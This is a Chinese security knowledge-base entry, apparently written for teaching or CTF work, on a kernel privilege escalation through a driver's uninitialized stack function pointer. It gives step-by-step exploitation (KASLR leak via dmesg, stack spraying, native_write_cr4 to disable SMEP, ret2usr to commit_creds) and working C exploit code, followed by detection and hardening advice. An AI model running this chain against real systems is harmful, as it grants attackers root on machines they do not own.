---
id: binary-pwn-kernel-uninitialized-stack-var-fn-pointer-cr4-smep-bypass
title: 内核驱动栈变量未初始化：预布置内核栈劫持函数指针，native_write_cr4 关 SMEP 后 commit_creds 提权
type: scenario
domain: binary
path: binary/pwn/kernel
technique: kernel-uninitialized-stack-var-fn-pointer-lpe
tags:
- binary
- pwn
- kernel
- lpe
- uninitialized-stack
- function-pointer
- smep
- commit-creds
- ioctl
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1267
  verified_at: '2026-12-14T19:43:05+08:00'
  notes: 已对照原文与唯一截图核对：option!=0走未初始化stack_obj、copy_to_stack布置内核栈、native_write_cr4关SMEP、commit_creds提权与root shell/flag截图一致；原文为教学驱动，未给版本
url: /docs/binary/pwn/kernel/binary-pwn-kernel-uninitialized-stack-var-fn-pointer-cr4-smep-bypass/
draft: false
kb_aliases:
- 内核栈变量未初始化
- uninitialized stack use
- 栈变量未初始化提权
- 内核栈布置函数指针
- native_write_cr4 关 SMEP
---

## 一句话结论

驱动在 `option == 0` 时才初始化栈上的 `stack_obj`，其他取值直接调用未初始化的 `s_obj.fn(s_obj.fn_arg)`；而另一个 ioctl 可把 4096 字节用户数据拷到内核栈。攻击者先借该 ioctl 在栈上布置「关闭 SMEP 的 CR4 值 + native_write_cr4 地址」并触发未初始化调用关闭 SMEP，再布置用户态 `get_root` 地址触发调用，执行 `commit_creds(prepare_kernel_cred(0))` 获得 root。

## 原理

- **未初始化栈变量**：`use_stack_obj()` 中 `volatile stack_obj s_obj` 仅在 `use_obj_arg->option == 0` 时初始化 `fn`/`fn_arg`；传入 `option != 0` 时两者保留内核栈上的残留数据，随后 `s_obj.fn(s_obj.fn_arg)` 用残留值做间接调用。`volatile` 阻止编译器优化掉该变量。
- **栈残留可控**：同驱动的 `copy_to_stack()` 把用户提供的 4096 字节拷贝到内核栈 `char buff[4096]`（只把最后一字节置 0）。同一线程、同一 CPU 上内核栈会被复用，先调 alloc ioctl 写入数据，再调 use ioctl 时 `use_stack_obj` 的栈帧与刚写入区域重叠，未初始化字段就取到攻击者布置的内容。
- **布局与命中**：`stack_obj { int do_callback; long fn_arg; void (*fn)(long); char buff[48]; }` 中 `fn_arg`、`fn` 相邻；用 16 字节步长在 4096 字节内重复写入「`fake_cr4` 的值（8 字节）+ `native_write_cr4` 内核地址（8 字节）」，保证不同栈对齐下 `fn_arg`/`fn` 都能命中目标值。
- **SMEP 绕过**：SMEP 开启时不能直接 ret2usr 执行用户态函数；先用未初始化调用执行 `native_write_cr4(fake_cr4)` 清掉 CR4 的 SMEP 位，再第二次布置用户态 `get_root` 地址并触发调用。
- **KASLR 泄露**：子进程故意触发 page fault，从 `dmesg` 的 Call Trace/RIP 读出内核地址，减去已知偏移得到 kernel base，再计算 `native_write_cr4`、`prepare_kernel_cred`、`commit_creds` 地址（示例基址 0xffffffff81000000，三个函数地址由基址 + 偏移得到）。
- **单核绑定**：`sched_setaffinity` 把进程绑到 core0，避免只在一个核上关闭 SMEP 却在另一个核上执行 shell 导致失败。

## 触发条件

- 内核驱动存在「按条件初始化栈上函数指针、失败分支仍调用」的缺陷，且另有可控的内核栈写入路径（如 copy_from_user 到大栈缓冲区）。
- 内核栈可预测复用（同线程连续 ioctl/syscall），攻击者能布置残留数据。
- 能读取 `dmesg` 泄露内核基址（`dmesg_restrict=0`），或通过其他渠道获得 KASLR 偏移。
- 内核开启 SMEP（需先关 CR4）且未开启 SMAP/KPTI 等额外阻断；驱动接口可被非特权用户访问。

## 利用步骤

1. 打开漏洞驱动设备，`sched_setaffinity` 绑定 core0。
2. fork 子进程触发 page fault，父进程从 `dmesg` 读取 Call Trace/RIP，计算 kernel base 与 `native_write_cr4`、`prepare_kernel_cred`、`commit_creds` 地址。
3. 构造关闭 SMEP 位的 CR4 值 `fake_cr4`，把「fake_cr4 值 + native_write_cr4 地址」按 16 字节步长重复填满 4096 字节缓冲区，调 `UNINITIALISED_STACK_ALLOC` 布置内核栈。
4. 调 `UNINITIALISED_STACK_USE`，`option=1` 走未初始化分支，触发 `native_write_cr4(fake_cr4)` 关闭 SMEP。
5. 把用户态 `get_root` 函数地址按 8 字节步长重复填满缓冲区，再次 alloc + use 触发调用 `get_root()`；`get_root` 内执行 `commit_creds(prepare_kernel_cred(0))`。
6. `getuid()==0` 后 `system("/bin/sh")` 获得 root shell，读取 flag。

## PoC

漏洞函数（简化）：

```c
typedef struct stack_obj { int do_callback; long fn_arg; void (*fn)(long); char buff[48]; } stack_obj;
typedef struct use_obj_args { int option; long fn_arg; } use_obj_args;

noinline static int copy_to_stack(char __user *user_buff) {
    int ret; char buff[4096];
    ret = copy_from_user(buff, user_buff, 4096);
    buff[4095] = 0;
    return ret;
}
noinline static void use_stack_obj(use_obj_args *use_obj_arg) {
    volatile stack_obj s_obj;
    if (use_obj_arg->option == 0) {
        s_obj.fn = uninitialised_callback;
        s_obj.fn_arg = use_obj_arg->fn_arg;
    }
    s_obj.fn(s_obj.fn_arg);   // option != 0 时 fn/fn_arg 为栈残留
}
```

利用片段：

```c
char buf[4096];
struct use_obj_args use_obj = { .option = 1, .fn_arg = 1337 };

// 关 SMEP：重复布置 fake_cr4 值与 native_write_cr4 地址
for (int i = 0; i < 4096; i += 16) {
    memcpy(buf + i, &fake_cr4, 8);                 // 拷贝变量值
    memcpy(buf + i + 8, &native_write_cr4_addr, 8); // 拷贝内核函数地址值
}
ioctl(fd, UNINITIALISED_STACK_ALLOC, buf);
ioctl(fd, UNINITIALISED_STACK_USE, &use_obj);

// 提权：重复布置 get_root 地址
size_t get_root_addr = (size_t)&get_root;
for (int i = 0; i < 4096; i += 8)
    memcpy(buf + i, &get_root_addr, 8);
ioctl(fd, UNINITIALISED_STACK_ALLOC, buf);
ioctl(fd, UNINITIALISED_STACK_USE, &use_obj);

if (getuid() == 0) system("/bin/sh");
```

## 变体与关联

- 变体：真实驱动中栈残留可能来自其他 syscall 的参数/临时缓冲区，不一定是同驱动的 alloc 接口；也可用堆喷/消息队列等影响栈内容。
- 变体：关闭 SMEP 后可 ret2usr 执行任意用户态函数；若无法关 SMEP，改用内核 ROP 调 `commit_creds(prepare_kernel_cred(0))`。
- 关联：[[binary-pwn-kernel-smep-bypass-kernel-rop-commit-creds]]（SMEP 下用 ROP 替代 ret2usr）、[[binary-pwn-kernel-stack-overflow-struct-function-pointer-run-cmd]]（栈溢出覆盖结构体函数指针的同类目标）、[[binary-pwn-kernel-module-mmap-low-address-shellcode-ret2usr]]（ret2usr 变体）。
- 边界：编译器默认初始化栈变量、结构体 memset、SMEP/SMAP/KPTI 全开且无法关 CR4、`dmesg_restrict=1` 且无其他泄露渠道时，该链不成立或需换手法。

## 检测与防御

- 检测：驱动中出现「条件分支只初始化部分字段、之后无条件调用函数指针」的模式；`copy_from_user` 到大尺寸栈缓冲区；非特权用户高频调用同一驱动 ioctl；`dmesg` 中出现驱动函数的 Call Trace。
- 防御：编译期启用 `-ftrivial-auto-var-init=zero`（或等价栈初始化）；结构体定义时清零、调用前校验函数指针非空且在合法范围；避免把用户可控数据拷入大栈缓冲区（改用堆分配并初始化）。
- 加固：开启 SMEP/SMAP/KPTI 并保持微码更新；限制 `dmesg` 读取（`dmesg_restrict=1`）与 `kptr_restrict=2`；驱动接口加权限校验；对内核模块做代码审计与模糊测试。
